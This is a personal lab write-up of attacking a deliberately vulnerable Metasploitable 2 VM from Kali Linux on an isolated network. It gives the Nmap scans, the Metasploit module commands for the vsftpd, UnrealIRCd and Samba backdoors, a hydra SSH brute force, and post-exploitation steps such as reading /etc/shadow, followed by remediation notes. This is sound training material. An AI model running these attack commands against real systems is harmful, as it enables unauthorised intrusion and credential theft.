# Building a Vulnerable Lab: Metasploitable 2 + Kali Linux

A personal practice lab for learning offensive security fundamentals — deployed, enumerated, and attacked end-to-end. This writeup documents the setup and the exploitation process, and doubles as a reference for the next lab I build.

## Table of Contents
- [Objective](#objective)
- [Lab Architecture](#lab-architecture)
- [Setup: Deploying the Lab](#setup-deploying-the-lab)
- [Reconnaissance](#reconnaissance)
- [Exploitation](#exploitation)
- [Post-Exploitation](#post-exploitation)
- [Key Takeaways](#key-takeaways)
- [Remediation Notes](#remediation-notes)
- [References](#references)

## Objective

Metasploitable 2 is a deliberately vulnerable Ubuntu-based Linux VM built for practicing penetration testing. The goal of this lab was to:

1. Stand up an isolated attack range (Kali Linux as attacker, Metasploitable 2 as target).
2. Perform a full reconnaissance → exploitation → post-exploitation cycle.
3. Document each step clearly enough to be reproducible and useful as a portfolio piece.

## Lab Architecture

| Component | Role | IP (example) |
|---|---|---|
| Kali Linux | Attacker machine | 192.168.56.10 |
| Metasploitable 2 | Target (vulnerable Ubuntu 8.04) | 192.168.56.20 |
| Hypervisor | VirtualBox, Host-Only network | — |

Both VMs sit on a **host-only network** so the lab never touches the internet or the host's LAN — this is deliberate: Metasploitable 2 is intentionally full of unpatched services and should never be exposed to a real network.

```
[Kali Linux] <---- Host-Only Adapter ----> [Metasploitable 2]
     |                                            |
  Attacker                                     Target
  192.168.56.10                            192.168.56.20
```

## Setup: Deploying the Lab

1. **Download images**
   - Kali Linux VM image from the official Kali site.
   - Metasploitable 2 image from SourceForge (official Rapid7 distribution).

2. **Import into VirtualBox**
   - Imported both `.ova`/`.vmdk` files as separate VMs.
   - Allocated 2 GB RAM / 2 vCPU to Kali, 512 MB RAM / 1 vCPU to Metasploitable 2 (it's a lightweight, old-kernel VM).

3. **Network configuration**
   - Created a Host-Only Adapter (`vboxnet0`) in VirtualBox's network manager.
   - Set both VMs' network adapter to **Host-Only** — no bridged or NAT adapter on the target, so it's unreachable from outside the virtual network.

4. **Verify connectivity**
   ```bash
   # From Kali
   ping -c 4 192.168.56.20
   ```
   Confirmed the target responded and both machines could see each other but neither had internet-routable exposure.

5. **Snapshot before touching anything**
   - Took a clean VirtualBox snapshot of Metasploitable 2 immediately after boot, so the lab can be reset to a known-vulnerable state after each exploitation run.

## Reconnaissance

**Host discovery and port scanning with Nmap:**

```bash
nmap -sV -sC -p- 192.168.56.20 -oN nmap_full_scan.txt
```

Notable open ports/services identified:

| Port | Service | Version |
|---|---|---|
| 21 | FTP | vsftpd 2.3.4 (backdoored) |
| 22 | SSH | OpenSSH 4.7p1 |
| 23 | Telnet | Linux telnetd |
| 25 | SMTP | Postfix |
| 80 | HTTP | Apache 2.2.8 |
| 139/445 | SMB | Samba 3.0.20 |
| 3306 | MySQL | 5.0.51a |
| 5432 | PostgreSQL | 8.3 |
| 6667 | IRC | UnrealIRCd (backdoored) |
| 8180 | HTTP | Apache Tomcat/Coyote |

Ran targeted NSE scripts against a few services for banner/vuln detail, e.g.:

```bash
nmap --script=vuln -p 21,445,6667 192.168.56.20
```

This flagged the vsftpd 2.3.4 backdoor and the UnrealIRCd backdoor immediately — both are textbook Metasploitable findings.

## Exploitation

I picked a few of the classic, well-documented vulnerabilities to practice full exploit chains rather than trying to pop every service:

**1. vsftpd 2.3.4 backdoor (port 21)**
```bash
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.20
run
```
Result: dropped straight into a root shell — this is a backdoored version of the FTP daemon that opens a listener on port 6200 when triggered by a malformed username.

**2. UnrealIRCd backdoor (port 6667)**
```bash
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.56.20
run
```
Result: remote code execution as the service user via a trojanized version of the IRC daemon.

**3. Samba usermap script (port 139/445)**
```bash
use exploit/multi/samba/usermap_script
set RHOSTS 192.168.56.20
run
```
Result: root shell via command injection in Samba's `username map script` option.

**4. Bind shell / brute force practice (SSH, port 22)**
Used `hydra` against SSH with a small custom wordlist (not rockyou.txt in full — kept it short for the practice run) to reinforce brute-force methodology and rate-limiting awareness:
```bash
hydra -l msfadmin -P wordlist.txt ssh://192.168.56.20
```

## Post-Exploitation

Once shells were obtained, I practiced basic post-exploitation hygiene rather than just "getting root and stopping":

- Confirmed privilege level: `id`, `whoami`, `uname -a`
- Enumerated `/etc/passwd` and `/etc/shadow` to understand user accounts on the box.
- Located and reviewed the flags/services that made each vuln possible (e.g., inspected the vsftpd config to see how the backdoor was introduced).
- Practiced pivoting a Meterpreter session from a plain shell using `sessions -u`.
- Cleaned up: killed sessions and reverted to the clean snapshot after each exploitation run so the lab stays reusable.

## Key Takeaways

- **Reconnaissance depth matters more than tool count.** A thorough Nmap scan with version detection told me exactly which known CVEs/backdoors to target — no guessing.
- **Old, intentionally vulnerable software teaches root cause, not just "run this exploit."** Reading *why* vsftpd 2.3.4 was backdoored (a supply-chain compromise of the source tarball) was more valuable than the Metasploit module itself.
- **Isolation discipline is a habit worth building early.** Host-only networking + snapshots meant I could break things freely without any risk to my host machine or network.
- **Documentation while attacking, not after, produces a much better writeup.** I kept a running notes file (`nmap_full_scan.txt`, exploit commands, timestamps) during the session instead of trying to reconstruct it afterward.

## Remediation Notes

Even though this is a training exercise, I documented what a defender should have done for each vuln, since that mapping is half the point of this kind of exercise:

- **vsftpd backdoor** → verify package integrity/checksums before deployment; monitor for unexpected listening ports.
- **UnrealIRCd backdoor** → same supply-chain lesson; pin and verify source downloads.
- **Samba usermap RCE** → disable `username map script` unless explicitly required; patch to a fixed version.
- **Telnet/FTP in cleartext** → replace with SSH/SFTP; cleartext auth protocols should not be exposed even internally.
- **Weak SSH credentials** → enforce key-based auth and account lockout policies.

## References

- Rapid7, *Metasploitable 2 Documentation*
- Offensive Security, *Kali Linux Documentation*
- Nmap Reference Guide
- Metasploit Unleashed (Offensive Security)

---
*This lab was built and run entirely offline in an isolated host-only virtual network for personal skill-building. No systems outside the lab were scanned or accessed.*
